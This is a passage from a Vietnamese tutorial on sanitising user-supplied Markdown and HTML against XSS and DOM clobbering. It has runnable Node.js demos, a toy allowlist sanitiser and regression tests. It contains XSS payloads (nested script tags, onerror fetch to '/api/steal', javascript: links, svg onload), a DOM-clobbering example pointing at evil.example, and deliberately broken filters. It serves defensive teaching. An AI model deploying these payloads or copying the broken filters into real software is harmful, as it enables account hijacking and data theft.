const scriptUrl = window.APP_CONFIG?.href || '/static/app.js';
<span class="tok-comment">// Lúc này window.APP_CONFIG chính là thẻ &lt;a&gt; của kẻ xấu!</span>
<span class="tok-comment">// scriptUrl biến thành "https://evil.example/payload.js" mà KHÔNG cần một thẻ &lt;script&gt; nào!</span></code></pre>

<p><strong>Cách chặn DOM Clobbering:</strong> bỏ <code>id</code> và <code>name</code> khỏi danh sách thuộc tính cho phép nếu tính năng không cần neo mục lục. Nếu tài liệu Markdown thật sự cần neo tiêu đề (heading anchor), hãy tự động gắn tiền tố cố định kiểu <code>user-content-</code> vào mọi <code>id</code> do người dùng tạo (đúng cách GitHub đang làm) hoặc bật cờ <code>SANITIZE_NAMED_PROPS: true</code> trong DOMPurify.</p>

<h3>5. Chạy thử từng bước trên máy bạn (Node.js thuần, không cần cài gói npm)</h3>
<p>Để nhìn rõ từng bánh răng bên trong một bộ làm sạch hoạt động thế nào, bạn hãy chạy bốn script Node.js tự đủ ngay trên máy mình (Node.js ≥ 22.13 đã có sẵn <code>node:sqlite</code> không cần cờ — thấy dòng <code>ExperimentalWarning</code> là bình thường; Node 22.5–22.12 cần thêm cờ <code>--experimental-sqlite</code>). Ta tự viết một bộ làm sạch theo danh sách trắng tối giản để <em>hiểu tận gốc</em> — nhưng luôn khắc cốt ghi tâm nguyên tắc đi làm: <strong>trên production LUÔN dùng thư viện đã được kiểm toán như DOMPurify hoặc <code>sanitize-html</code>, tuyệt đối không dùng parser tự viết.</strong></p>

<h4>Demo 1: Thấy tận mắt bộ lọc Regex + đường ống Markdown sai thứ tự để lọt 5/5 đòn tấn công</h4>
<p>Chạy <code>node chay/sec-2-3-sanitize/01-regex-va-markdown-lo-hong.mjs</code>. Hãy chú ý hai điểm cực đắt trong output: ở Case 1, khi Regex cắt cặp <code>&lt;script&gt;&lt;/script&gt;</code> bên trong đi, hai mảnh <code>&lt;scr</code> và <code>ipt&gt;</code> bên ngoài ghép khít lại thành một thẻ <code>&lt;script&gt;alert("pwn")&lt;/script&gt;</code> sống nguyên vẹn; ở Case 4, đường link Markdown không hề có một dấu <code>&lt; &gt;</code> nào khi đi qua bộ lọc, nhưng ngay sau bước render lại biến thành <code>href="javascript:..."</code>.</p>

<pre><code class="language-javascript"><span class="tok-comment">// 01-regex-va-markdown-lo-hong.mjs</span>
<span class="tok-comment">// Minh hoạ vì sao bộ lọc Regex danh sách đen và đường ống Markdown sai thứ tự đều bị vượt qua.</span>
<span class="tok-comment">// Chạy: node chay/sec-2-3-sanitize/01-regex-va-markdown-lo-hong.mjs</span>

<span class="tok-comment">// Cách vá NHẦM hay gặp: dùng Regex cắt thẻ &lt;script&gt; (danh sách đen)</span>
function badRegexSanitize(input) {
  return String(input).replace(/&lt;script&#92;b[^&gt;]*&gt;[&#92;s&#92;S]*?&lt;&#92;/script&gt;/gi, '');
}

<span class="tok-comment">// Bộ render Markdown tối giản: chuyển **đậm**, [nhãn](url), giữ nguyên HTML thô (như CommonMark mặc định)</span>
function naiveMarkdownToHtml(md) {
  let html = String(md);
  html = html.replace(/&#92;*&#92;*([^*]+)&#92;*&#92;*/g, '&lt;strong&gt;$1&lt;/strong&gt;');
  html = html.replace(/&#92;[([^&#92;]]+)&#92;]&#92;(((?:[^()]+|&#92;([^()]*&#92;))+)&#92;)/g, '&lt;a href="$2"&gt;$1&lt;/a&gt;');
  return &#96;&lt;p&gt;&#36;{html}&lt;/p&gt;&#96;;
}

<span class="tok-comment">// Đường ống SAI: "làm sạch" chuỗi Markdown TRƯỚC, rồi mới render Markdown sang HTML</span>
function brokenPipeline(userMarkdown) {
  const cleaned = badRegexSanitize(userMarkdown);
  return naiveMarkdownToHtml(cleaned);
}

<span class="tok-comment">// Kiểm tra xem HTML đầu ra còn chứa dấu hiệu thực thi script nguy hiểm hay không</span>
function detectDangerousHtml(html) {
  const findings = [];
  if (/&lt;script&#92;b/i.test(html)) findings.push('raw &lt;script&gt; tag');
  if (/&#92;bon[a-z]+&#92;s*=/i.test(html)) findings.push('inline event handler (on*=)');
  if (/href&#92;s*=&#92;s*["']?&#92;s*(?:javascript|data)&#92;s*:/i.test(html)) {
    findings.push('dangerous URL scheme in href');
  }
  if (/&lt;svg&#92;b/i.test(html)) findings.push('executable &lt;svg&gt; tag');
  return findings;
}

const payloads = [
  {
    name: '1. Nested script tag (lồng thẻ tái tạo &lt;script&gt; sau regex 1 lượt)',
    input: '&lt;scr&lt;script&gt;&lt;/script&gt;ipt&gt;alert("pwn")&lt;/scr&lt;script&gt;&lt;/script&gt;ipt&gt;',
  },
  {
    name: '2. Image onerror (không hề dùng thẻ &lt;script&gt;)',
    input: 'Ảnh phòng lab: &lt;img src=x onerror="fetch(&#92;'/api/steal&#92;')"&gt;',
  },
  {
    name: '3. Mixed-case javascript: link trong HTML thô',
    input: '&lt;a href="JaVaScRiPt:alert(1)"&gt;Tải slide bài giảng&lt;/a&gt;',
  },
  {
    name: '4. Markdown link độc (không có dấu &lt; &gt; lúc đi qua bộ lọc!)',
    input: '**Thông báo:** [Xem kết quả học bổng](javascript:fetch(&#92;'/api/promote&#92;'))',
  },
  {
    name: '5. Markdown trộn Raw HTML &lt;svg onload&gt;',
    input: 'Ghi chú nhóm **SWP391**: &lt;svg onload="alert(&#92;'xss&#92;')"&gt;',
  },
];

console.log('=== DEMO 1: BO LOC REGEX + PIPELINE MARKDOWN SAI THU TU ===');
let bypassed = 0;
for (const p of payloads) {
  const out = brokenPipeline(p.input);
  const issues = detectDangerousHtml(out);
  if (issues.length &gt; 0) bypassed++;
  console.log(&#96;&#92;n[Case &#36;{p.name}]&#96;);
  console.log(&#96;  Input : &#36;{p.input}&#96;);
  console.log(&#96;  Output: &#36;{out}&#96;);
  console.log(&#96;  Status: &#36;{issues.length &gt; 0 ? 'BYPASSED -&gt; ' + issues.join(', ') : 'BLOCKED'}&#96;);
}
console.log(&#96;&#92;nTong ket: &#36;{bypassed}/&#36;{payloads.length} payload vuot qua bo loc.&#96;);</code></pre>

<div class="out">=== DEMO 1: BO LOC REGEX + PIPELINE MARKDOWN SAI THU TU ===

[Case 1. Nested script tag (lồng thẻ tái tạo &lt;script&gt; sau regex 1 lượt)]
  Input : &lt;scr&lt;script&gt;&lt;/script&gt;ipt&gt;alert("pwn")&lt;/scr&lt;script&gt;&lt;/script&gt;ipt&gt;
  Output: &lt;p&gt;&lt;script&gt;alert("pwn")&lt;/script&gt;&lt;/p&gt;
  Status: BYPASSED -&gt; raw &lt;script&gt; tag

[Case 2. Image onerror (không hề dùng thẻ &lt;script&gt;)]
  Input : Ảnh phòng lab: &lt;img src=x onerror="fetch('/api/steal')"&gt;
  Output: &lt;p&gt;Ảnh phòng lab: &lt;img src=x onerror="fetch('/api/steal')"&gt;&lt;/p&gt;
  Status: BYPASSED -&gt; inline event handler (on*=)

[Case 3. Mixed-case javascript: link trong HTML thô]
  Input : &lt;a href="JaVaScRiPt:alert(1)"&gt;Tải slide bài giảng&lt;/a&gt;
  Output: &lt;p&gt;&lt;a href="JaVaScRiPt:alert(1)"&gt;Tải slide bài giảng&lt;/a&gt;&lt;/p&gt;
  Status: BYPASSED -&gt; dangerous URL scheme in href

[Case 4. Markdown link độc (không có dấu &lt; &gt; lúc đi qua bộ lọc!)]
  Input : **Thông báo:** [Xem kết quả học bổng](javascript:fetch('/api/promote'))
  Output: &lt;p&gt;&lt;strong&gt;Thông báo:&lt;/strong&gt; &lt;a href="javascript:fetch('/api/promote')"&gt;Xem kết quả học bổng&lt;/a&gt;&lt;/p&gt;
  Status: BYPASSED -&gt; dangerous URL scheme in href

[Case 5. Markdown trộn Raw HTML &lt;svg onload&gt;]
  Input : Ghi chú nhóm **SWP391**: &lt;svg onload="alert('xss')"&gt;
  Output: &lt;p&gt;Ghi chú nhóm &lt;strong&gt;SWP391&lt;/strong&gt;: &lt;svg onload="alert('xss')"&gt;&lt;/p&gt;
  Status: BYPASSED -&gt; inline event handler (on*=), executable &lt;svg&gt; tag

Tong ket: 5/5 payload vuot qua bo loc.</div>

<h4>Demo 2: Tự dựng đường ống đúng chuẩn Markdown → HTML → Allowlist Sanitiser</h4>
<div class="callout danger"><strong>Đồ chơi giảng dạy — KHÔNG an toàn cho production!</strong> Vì script này chạy thuần Node.js không cài gói npm nên nó đang dùng regex tách token (<code>/&lt;(&#92;/?)([a-zA-Z][a-zA-Z0-9-]*)([^&gt;]*)&gt;/</code>) — đúng kiểu rút gọn mà Mục 1 đã cảnh báo cấm đưa lên production. Các giới hạn rõ ràng của bản đồ chơi này gồm: (1) <strong>vỡ khi giá trị thuộc tính chứa dấu <code>&gt;</code></strong> (ví dụ <code>&lt;a title="a &gt; b" href="..."&gt;</code> bị cắt sớm ở dấu <code>&gt;</code> đầu tiên vì <code>[^&gt;]</code> không hiểu ngoặc kép); (2) <strong>làm rơi các link neo nội trang như <code>href="#neo"</code></strong> vì <code>new URL("#neo")</code> ném lỗi; và (3) <strong>HTML không cân bằng / lồng sai chỉ được xử lý tương đối</strong> chứ không chạy thuật toán dựng cây HTML5 đầy đủ, nên vẫn có nguy cơ lệch parser (mXSS). Chỉ dùng đoạn mã này để theo dõi cơ chế allowlist từng dòng; khi làm dự án thật, luôn dùng <strong>DOMPurify</strong> hoặc <strong>sanitize-html</strong>.</div>
<p>Bây giờ chạy <code>node chay/sec-2-3-sanitize/02-bo-lam-sach-allowlist.mjs</code>. Hãy để ý bốn quyết định thiết kế phản chiếu đúng cơ chế bên trong DOMPurify và <code>sanitize-html</code>: (1) render Markdown thành HTML <strong>trước</strong>, rồi mới chạy bộ làm sạch ở bước <strong>cuối</strong>; (2) <code>DROP_CONTENT_TAGS</code> cắt luôn cả ruột bên trong các thẻ nguy hiểm như <code>&lt;script&gt;</code>, <code>&lt;style&gt;</code>, <code>&lt;svg&gt;</code>, <code>&lt;iframe&gt;</code>, <code>&lt;math&gt;</code> và <code>&lt;noscript&gt;</code>; (3) hàm <code>safeHref()</code> giải mã thực thể HTML (<code>&amp;#106;</code>, <code>&amp;#x09;</code>), xoá ký tự điều khiển ASCII ẩn, rồi chỉ cho phép <code>https:</code>, <code>http:</code>, <code>mailto:</code> hoặc đường dẫn tương đối khớp <code>/^&#92;/(?![&#92;/&#92;&#92;])/</code> (chặn cả <code>//evil.example</code> lẫn <code>/&#92;evil.example</code>); và (4) <code>ALLOWED_ATTRS</code> cắt sạch <code>id</code>, <code>name</code> cùng mọi <code>on*</code>, đồng thời tự gắn <code>rel="noopener noreferrer ugc nofollow"</code> cho link ra ngoài do người dùng đăng (phòng hờ trình duyệt cũ, ẩn <code>Referer</code> và gắn nhãn UGC chống spam SEO).</p>

<pre><code class="language-javascript"><span class="tok-comment">// 02-bo-lam-sach-allowlist.mjs</span>
<span class="tok-comment">// ĐỒ CHƠI GIẢNG DẠY (KHÔNG AN TOÀN CHO PRODUCTION): minh hoạ nguyên lý Allowlist + tách token tối giản.</span>
<span class="tok-comment">// Production LUÔN dùng DOMPurify hoặc sanitize-html đã kiểm toán (không dùng regex tách thẻ).</span>
<span class="tok-comment">// Chạy: node chay/sec-2-3-sanitize/02-bo-lam-sach-allowlist.mjs</span>

import { pathToFileURL } from 'node:url';

const ALLOWED_TAGS = new Set([
  'p', 'br', 'strong', 'em', 'code', 'pre', 'ul', 'ol', 'li', 'blockquote', 'h3', 'a',
]);
const VOID_TAGS = new Set(['br']);
<span class="tok-comment">// Thẻ mà cả phần nội dung bên trong cũng phải bị loại bỏ hoàn toàn</span>
const DROP_CONTENT_TAGS = new Set(['script', 'style', 'iframe', 'svg', 'math', 'noscript']);
<span class="tok-comment">// Chỉ cho phép thuộc tính href trên thẻ &lt;a&gt; (chặn on*, style, id, name -&gt; chống XSS &amp; DOM Clobbering)</span>
const ALLOWED_ATTRS = {
  a: new Set(['href']),
};

export function escapeHtml(str) {
  return String(str)
    .replaceAll('&amp;', '&amp;amp;')
    .replaceAll('&lt;', '&amp;lt;')
    .replaceAll('&gt;', '&amp;gt;')
    .replaceAll('"', '&amp;quot;')
    .replaceAll("'", '&amp;#39;');
}

<span class="tok-comment">// Giải mã thực thể HTML cơ bản (&amp;#106;, &amp;#x6a;, &amp;colon;) để không bị giấu "javascript:"</span>
function decodeHtmlEntities(str) {
  return String(str)
    .replace(/&amp;#x([0-9a-f]+);?/gi, (_, hex) =&gt; String.fromCodePoint(parseInt(hex, 16)))
    .replace(/&amp;#([0-9]+);?/g, (_, dec) =&gt; String.fromCodePoint(parseInt(dec, 10)))
    .replace(/&amp;colon;/gi, ':')
    .replace(/&amp;tab;/gi, '&#92;t')
    .replace(/&amp;newline;/gi, '&#92;n')
    .replace(/&amp;amp;/gi, '&amp;');
}

export function safeHref(rawUrl) {
  <span class="tok-comment">// 1. Giải mã thực thể HTML, rồi xoá khoảng trắng &amp; ký tự điều khiển ẩn (ASCII 0x00-0x20)</span>
  const decoded = decodeHtmlEntities(rawUrl);
  const compact = decoded.replace(/[&#92;u0000-&#92;u0020]+/g, '');
  if (!compact) return null;

  <span class="tok-comment">// 2. Cho phép đường dẫn tương đối bắt đầu bằng "/" nhưng CHẶN "//" và "/&#92;"</span>
  if (/^&#92;/(?![&#92;/&#92;&#92;])/.test(compact)) {
    return decoded.trim();
  }

  <span class="tok-comment">// 3. Với URL tuyệt đối, chỉ chấp nhận giao thức trong danh sách trắng</span>
  try {
    const parsed = new URL(compact);
    if (parsed.protocol === 'https:' || parsed.protocol === 'http:' || parsed.protocol === 'mailto:') {
      return parsed.href;
    }
  } catch {
    return null;
  }
  return null;
}

<span class="tok-comment">// Bước 1 của pipeline ĐÚNG: Render Markdown sang HTML trước</span>
export function renderMarkdown(md) {
  let out = String(md);
  out = out.replace(/&#96;([^&#96;]+)&#96;/g, (_, c) =&gt; &#96;&lt;code&gt;&#36;{escapeHtml(c)}&lt;/code&gt;&#96;);
  out = out.replace(/&#92;*&#92;*([^*]+)&#92;*&#92;*/g, '&lt;strong&gt;$1&lt;/strong&gt;');
  out = out.replace(/&#92;*([^*]+)&#92;*/g, '&lt;em&gt;$1&lt;/em&gt;');
  out = out.replace(/&#92;[([^&#92;]]+)&#92;]&#92;(((?:[^()]+|&#92;([^()]*&#92;))+)&#92;)/g, (_, label, url) =&gt; {
    return &#96;&lt;a href="&#36;{escapeHtml(url)}"&gt;&#36;{label}&lt;/a&gt;&#96;;
  });
  return &#96;&lt;p&gt;&#36;{out}&lt;/p&gt;&#96;;
}

function parseAttributes(attrText) {
  const attrs = [];
  const re = /([a-zA-Z0-9_-]+)(?:&#92;s*=&#92;s*(?:"([^"]*)"|'([^']*)'|([^&#92;s"'=&lt;&gt;&#96;]+)))?/g;
  let m;
  while ((m = re.exec(attrText)) !== null) {
    const name = m[1].toLowerCase();
    const val = m[2] ?? m[3] ?? m[4] ?? '';
    attrs.push([name, val]);
  }
  return attrs;
}

<span class="tok-comment">// Bước 2 của pipeline ĐÚNG: Làm sạch HTML bằng bộ tách token + danh sách trắng nghiêm ngặt</span>
export function sanitizeHtmlAllowlist(dirtyHtml) {
  const input = String(dirtyHtml);
  const out = [];
  const openStack = [];
  let dropDepth = 0;
  let dropTagName = null;

  const tokenRe = /&lt;(&#92;/?)([a-zA-Z][a-zA-Z0-9-]*)([^&gt;]*)&gt;|([^&lt;]+)|(&lt;)/g;
  let m;
  while ((m = tokenRe.exec(input)) !== null) {
    const [, closingSlash, rawTag, rawAttrs, textChunk, strayLt] = m;

    if (textChunk !== undefined) {
      if (dropDepth === 0) out.push(escapeHtml(textChunk));
      continue;
    }
    if (strayLt !== undefined) {
      if (dropDepth === 0) out.push('&amp;lt;');
      continue;
    }

    const tag = rawTag.toLowerCase();
    const isClose = closingSlash === '/';

    if (dropDepth &gt; 0) {
      if (isClose &amp;&amp; tag === dropTagName) {
        dropDepth--;
        if (dropDepth === 0) dropTagName = null;
      } else if (!isClose &amp;&amp; tag === dropTagName) {
        dropDepth++;
      }
      continue;
    }

    if (!isClose &amp;&amp; DROP_CONTENT_TAGS.has(tag)) {
      dropDepth = 1;
      dropTagName = tag;
      continue;
    }

    if (!ALLOWED_TAGS.has(tag)) continue;

    if (isClose) {
      const idx = openStack.lastIndexOf(tag);
      if (idx !== -1) {
        while (openStack.length &gt; idx) out.push(&#96;&lt;/&#36;{openStack.pop()}&gt;&#96;);
      }
      continue;
    }

    const allowedSet = ALLOWED_ATTRS[tag];
    const cleanAttrs = [];
    let hasExternalHref = false;

    if (allowedSet) {
      for (const [attrName, attrVal] of parseAttributes(rawAttrs)) {
        if (!allowedSet.has(attrName)) continue;
        if (attrName === 'href') {
          const checked = safeHref(attrVal);
          if (checked) {
            cleanAttrs.push(&#96;href="&#36;{escapeHtml(checked)}"&#96;);
            if (/^https?:/i.test(checked)) hasExternalHref = true;
          }
        }
      }
    }

    if (tag === 'a' &amp;&amp; hasExternalHref) {
      <span class="tok-comment">// Phòng hờ trình duyệt cũ (noopener), ẩn Referer (noreferrer), gắn nhãn link UGC (ugc nofollow)</span>
      cleanAttrs.push('rel="noopener noreferrer ugc nofollow"');
    }

    const attrStr = cleanAttrs.length ? ' ' + cleanAttrs.join(' ') : '';
    out.push(&#96;&lt;&#36;{tag}&#36;{attrStr}&gt;&#96;);
    if (!VOID_TAGS.has(tag)) openStack.push(tag);
  }

  while (openStack.length &gt; 0) out.push(&#96;&lt;/&#36;{openStack.pop()}&gt;&#96;);
  return out.join('');
}

export function safeMarkdownPipeline(userMarkdown) {
  const renderedHtml = renderMarkdown(userMarkdown);
  return sanitizeHtmlAllowlist(renderedHtml);
}

if (process.argv[1] &amp;&amp; import.meta.url === pathToFileURL(process.argv[1]).href) {
  const samples = [
    {
      label: 'Hop le 1: Markdown binh thuong',
      input: 'Xem **huong dan** va &#96;npm test&#96; tai [tai lieu OWASP](https://owasp.org/Top10/2025/).',
    },
    {
      label: 'Hop le 2: Link noi bo tuong doi',
      input: 'Mo phong tai [Phong B301](/rooms/B301) cho nhom *SWP391*.',
    },
    {
      label: 'Doc 1: Nested &lt;script&gt; tag',
      input: '&lt;scr&lt;script&gt;&lt;/script&gt;ipt&gt;alert("pwn")&lt;/scr&lt;script&gt;&lt;/script&gt;ipt&gt;',
    },
    {
      label: 'Doc 2: &lt;img onerror&gt;',
      input: 'Anh phong lab: &lt;img src=x onerror="fetch(&#92;'/api/steal&#92;')"&gt;',
    },
    {
      label: 'Doc 3: Mixed-case + HTML entity javascript:',
      input: '&lt;a href="&amp;#106;aVa&amp;#x09;ScRiPt:alert(1)"&gt;Tai slide&lt;/a&gt;',
    },
    {
      label: 'Doc 4: Markdown link javascript:',
      input: '**Thong bao:** [Xem hoc bong](javascript:fetch(&#92;'/api/promote&#92;'))',
    },
    {
      label: 'Doc 5: Markdown tron &lt;svg onload&gt; &amp; DOM clobbering id/name',
      input: '&lt;a id="config" name="api" href=&quot;/ok&quot;&gt;OK&lt;/a&gt; &lt;svg onload="alert(1)"&gt;bad&lt;/svg&gt;',
    },
  ];

  console.log('=== DEMO 2: PIPELINE DUNG (MARKDOWN -&gt; HTML -&gt; ALLOWLIST SANITISE) ===');
  for (const s of samples) {
    const clean = safeMarkdownPipeline(s.input);
    console.log(&#96;&#92;n[&#36;{s.label}]&#96;);
    console.log(&#96;  In : &#36;{s.input}&#96;);
    console.log(&#96;  Out: &#36;{clean}&#96;);
  }
}</code></pre>

<div class="out">=== DEMO 2: PIPELINE DUNG (MARKDOWN -&gt; HTML -&gt; ALLOWLIST SANITISE) ===

[Hop le 1: Markdown binh thuong]
  In : Xem **huong dan** va &#96;npm test&#96; tai [tai lieu OWASP](https://owasp.org/Top10/2025/).
  Out: &lt;p&gt;Xem &lt;strong&gt;huong dan&lt;/strong&gt; va &lt;code&gt;npm test&lt;/code&gt; tai &lt;a href="https://owasp.org/Top10/2025/" rel="noopener noreferrer ugc nofollow"&gt;tai lieu OWASP&lt;/a&gt;.&lt;/p&gt;

[Hop le 2: Link noi bo tuong doi]
  In : Mo phong tai [Phong B301](/rooms/B301) cho nhom *SWP391*.
  Out: &lt;p&gt;Mo phong tai &lt;a href=&quot;/rooms/B301&quot;&gt;Phong B301&lt;/a&gt; cho nhom &lt;em&gt;SWP391&lt;/em&gt;.&lt;/p&gt;

[Doc 1: Nested &lt;script&gt; tag]
  In : &lt;scr&lt;script&gt;&lt;/script&gt;ipt&gt;alert("pwn")&lt;/scr&lt;script&gt;&lt;/script&gt;ipt&gt;
  Out: &lt;p&gt;ipt&amp;gt;alert(&amp;quot;pwn&amp;quot;)ipt&amp;gt;&lt;/p&gt;

[Doc 2: &lt;img onerror&gt;]
  In : Anh phong lab: &lt;img src=x onerror="fetch('/api/steal')"&gt;
  Out: &lt;p&gt;Anh phong lab: &lt;/p&gt;

[Doc 3: Mixed-case + HTML entity javascript:]
  In : &lt;a href="&amp;#106;aVa&amp;#x09;ScRiPt:alert(1)"&gt;Tai slide&lt;/a&gt;
  Out: &lt;p&gt;&lt;a&gt;Tai slide&lt;/a&gt;&lt;/p&gt;

[Doc 4: Markdown link javascript:]
  In : **Thong bao:** [Xem hoc bong](javascript:fetch('/api/promote'))
  Out: &lt;p&gt;&lt;strong&gt;Thong bao:&lt;/strong&gt; &lt;a&gt;Xem hoc bong&lt;/a&gt;&lt;/p&gt;

[Doc 5: Markdown tron &lt;svg onload&gt; &amp; DOM clobbering id/name]
  In : &lt;a id="config" name="api" href=&quot;/ok&quot;&gt;OK&lt;/a&gt; &lt;svg onload="alert(1)"&gt;bad&lt;/svg&gt;
  Out: &lt;p&gt;&lt;a href=&quot;/ok&quot;&gt;OK&lt;/a&gt; &lt;/p&gt;</div>

<p>Hãy đọc kỹ từng dòng output: mọi định dạng hợp lệ (in đậm, in nghiêng, inline code, link ngoài và link nội bộ) được giữ nguyên đẹp đẽ kèm <code>rel="noopener noreferrer ugc nofollow"</code> cho link ngoài do người dùng đăng; còn cả năm đòn tấn công — kể cả chuỗi ngụy trang bằng thực thể HTML <code>&amp;#106;aVa&amp;#x09;ScRiPt:</code>, link Markdown <code>javascript:</code>, thẻ <code>&lt;svg onload&gt;</code> và thuộc tính <code>id</code>/<code>name</code> gây DOM Clobbering — đều bị vô hiệu hoá hoàn toàn.</p>

<h4>Demo 3: Lưu Markdown trong SQLite + bẫy chết người khi sửa chuỗi SAU bước làm sạch</h4>
<p>Chạy <code>node chay/sec-2-3-sanitize/03-luu-csdl-va-bay-hau-sanitise.mjs</code>. Phần A mô phỏng cách lưu chuẩn trong CSDL (giữ nguyên cột <code>body_md</code> để sửa bài + cột <code>body_html_clean</code> kèm <code>sanitizer_version</code> để hiển thị). Phần B chứng minh vì sao chạy thêm một hàm biến đổi shortcode/auto-link <em>SAU</em> khi sanitise sẽ tự tay mở lại XSS sống sờ sờ: trình duyệt sẽ giải mã <code>&amp;quot;</code> bên trong thuộc tính <code>href="javascript:fetch(&amp;quot;/api/me&amp;quot;)"</code> rồi chạy đúng đoạn <code>fetch("/api/me")</code> khi nạn nhân bấm vào!</p>

<pre><code class="language-javascript"><span class="tok-comment">// 03-luu-csdl-va-bay-hau-sanitise.mjs</span>
<span class="tok-comment">// Mô phỏng luồng lưu Markdown vào SQLite + 2 bẫy thực chiến:</span>
<span class="tok-comment">// (A) Lưu Markdown gốc vs. HTML đã làm sạch; (B) Biến đổi chuỗi SAU khi sanitise làm hở lại XSS!</span>
<span class="tok-comment">// Chạy: node chay/sec-2-3-sanitize/03-luu-csdl-va-bay-hau-sanitise.mjs</span>

import { DatabaseSync } from 'node:sqlite';
import { safeMarkdownPipeline, sanitizeHtmlAllowlist } from './02-bo-lam-sach-allowlist.mjs';

const db = new DatabaseSync(':memory:');
db.exec(&#96;
  CREATE TABLE posts (
    id INTEGER PRIMARY KEY AUTOINCREMENT,
    author TEXT NOT NULL,
    body_md TEXT NOT NULL,
    body_html_clean TEXT NOT NULL,
    sanitizer_version TEXT NOT NULL
  );
&#96;);

const insertPost = db.prepare(&#96;
  INSERT INTO posts (author, body_md, body_html_clean, sanitizer_version)
  VALUES (?, ?, ?, ?)
&#96;);
const listPosts = db.prepare('SELECT id, author, body_md, body_html_clean, sanitizer_version FROM posts');

const submissions = [
  {
    author: 'minh@fpt.edu.vn',
    md: 'Nhom minh cap nhat **tien do tuan 4** tai [Repo SWP391](https://github.com/org/labflow).',
  },
  {
    author: 'mallory@fpt.edu.vn',
    md: 'Xem [diem danh](javascript:fetch(&#92;'/api/admin&#92;')) &lt;img src=x onerror="alert(1)"&gt;',
  },
];

for (const s of submissions) {
  const cleanHtml = safeMarkdownPipeline(s.md);
  insertPost.run(s.author, s.md, cleanHtml, 'allowlist-v1');
}

console.log('=== DEMO 3A: LUU MARKDOWN GOC + HTML DA LAM SACH TRONG SQLITE ===');
for (const row of listPosts.all()) {
  console.log(&#96;&#92;n[Post #&#36;{row.id} - &#36;{row.author}] (policy: &#36;{row.sanitizer_version})&#96;);
  console.log(&#96;  Raw MD (cho Edit) : &#36;{row.body_md}&#96;);
  console.log(&#96;  Clean HTML (View) : &#36;{row.body_html_clean}&#96;);
}

<span class="tok-comment">// BẪY CHẾT NGƯỜI: mở rộng shortcode thành thẻ HTML sống SAU khi đã sanitise!</span>
function brokenPostSanitizeShortcode(userInput) {
  const sanitized = sanitizeHtmlAllowlist(userInput);
  return sanitized.replace(/&#92;[LINK:([^|&#92;]]+)&#92;|([^&#92;]]+)&#92;]/g, '&lt;a href="$1"&gt;$2&lt;/a&gt;');
}

function fixedPreSanitizeShortcode(userInput) {
  <span class="tok-comment">// ĐÚNG: mở rộng shortcode thành HTML TRƯỚC, rồi đưa TOÀN BỘ qua sanitiser ở bước cuối cùng</span>
  const expanded = String(userInput).replace(/&#92;[LINK:([^|&#92;]]+)&#92;|([^&#92;]]+)&#92;]/g, '&lt;a href="$1"&gt;$2&lt;/a&gt;');
  return sanitizeHtmlAllowlist(expanded);
}

const postSanitizeAttack = 'Tai lieu mat: [LINK:javascript:fetch("/api/me")|Bam xem ngay]';
const postSanitizeLegit = 'Tai lieu chuan: [LINK:https://owasp.org/Top10/2025/|OWASP 2025]';

console.log('&#92;n=== DEMO 3B: BAY XU LY CHUOI SAU KHI SANITISE (RE-INTRODUCING XSS) ===');
console.log(&#96;  Attack input        : &#36;{postSanitizeAttack}&#96;);
console.log(&#96;  Sau sanitise (SAI)  : &#36;{brokenPostSanitizeShortcode(postSanitizeAttack)}&#96;);
console.log(&#96;  Truoc sanitise (OK) : &#36;{fixedPreSanitizeShortcode(postSanitizeAttack)}&#96;);
console.log(&#96;  Legit input         : &#36;{postSanitizeLegit}&#96;);
console.log(&#96;  Truoc sanitise (OK) : &#36;{fixedPreSanitizeShortcode(postSanitizeLegit)}&#96;);</code></pre>

<div class="out">=== DEMO 3A: LUU MARKDOWN GOC + HTML DA LAM SACH TRONG SQLITE ===

[Post #1 - minh@fpt.edu.vn] (policy: allowlist-v1)
  Raw MD (cho Edit) : Nhom minh cap nhat **tien do tuan 4** tai [Repo SWP391](https://github.com/org/labflow).
  Clean HTML (View) : &lt;p&gt;Nhom minh cap nhat &lt;strong&gt;tien do tuan 4&lt;/strong&gt; tai &lt;a href=&quot;https://github.com/org/labflow&quot; rel="noopener noreferrer ugc nofollow"&gt;Repo SWP391&lt;/a&gt;.&lt;/p&gt;

[Post #2 - mallory@fpt.edu.vn] (policy: allowlist-v1)
  Raw MD (cho Edit) : Xem [diem danh](javascript:fetch('/api/admin')) &lt;img src=x onerror="alert(1)"&gt;
  Clean HTML (View) : &lt;p&gt;Xem &lt;a&gt;diem danh&lt;/a&gt; &lt;/p&gt;

=== DEMO 3B: BAY XU LY CHUOI SAU KHI SANITISE (RE-INTRODUCING XSS) ===
  Attack input        : Tai lieu mat: [LINK:javascript:fetch("/api/me")|Bam xem ngay]
  Sau sanitise (SAI)  : Tai lieu mat: &lt;a href="javascript:fetch(&amp;quot;/api/me&amp;quot;)"&gt;Bam xem ngay&lt;/a&gt;
  Truoc sanitise (OK) : Tai lieu mat: &lt;a&gt;Bam xem ngay&lt;/a&gt;
  Legit input         : Tai lieu chuan: [LINK:https://owasp.org/Top10/2025/|OWASP 2025]
  Truoc sanitise (OK) : Tai lieu chuan: &lt;a href="https://owasp.org/Top10/2025/" rel="noopener noreferrer ugc nofollow"&gt;OWASP 2025&lt;/a&gt;</div>

<h4>Demo 4: Khoá chặt bộ làm sạch bằng test hồi quy tự động</h4>
<p>Mọi bản vá bảo mật đều cần <strong>regression test (test hồi quy)</strong> để ba sprint sau không đồng đội nào vô tình nới lỏng <code>ALLOWED_TAGS</code> hay làm hỏng bước kiểm tra URL. Chạy <code>node --test chay/sec-2-3-sanitize/04-test-hoi-quy-sanitize.mjs</code>:</p>

<pre><code class="language-javascript"><span class="tok-comment">// 04-test-hoi-quy-sanitize.mjs</span>
<span class="tok-comment">// Bộ test hồi quy tự động bằng node:test (có sẵn trong Node.js).</span>
<span class="tok-comment">// Chạy: node --test chay/sec-2-3-sanitize/04-test-hoi-quy-sanitize.mjs</span>

import test from 'node:test';
import assert from 'node:assert/strict';
import { safeMarkdownPipeline, sanitizeHtmlAllowlist, safeHref } from './02-bo-lam-sach-allowlist.mjs';

test('1. Giu nguyen dinh dang Markdown hop le va link https', () =&gt; {
  const html = safeMarkdownPipeline('Chao **ban** *moi*, dung &#96;npm test&#96; tai [OWASP](https://owasp.org/).');
  assert.equal(
    html,
    '&lt;p&gt;Chao &lt;strong&gt;ban&lt;/strong&gt; &lt;em&gt;moi&lt;/em&gt;, dung &lt;code&gt;npm test&lt;/code&gt; tai &lt;a href="https://owasp.org/" rel="noopener noreferrer ugc nofollow"&gt;OWASP&lt;/a&gt;.&lt;/p&gt;',
  );
});

test('2. Cat bo the &lt;script&gt; va bien the long &lt;scr&lt;script&gt;ipt&gt;', () =&gt; {
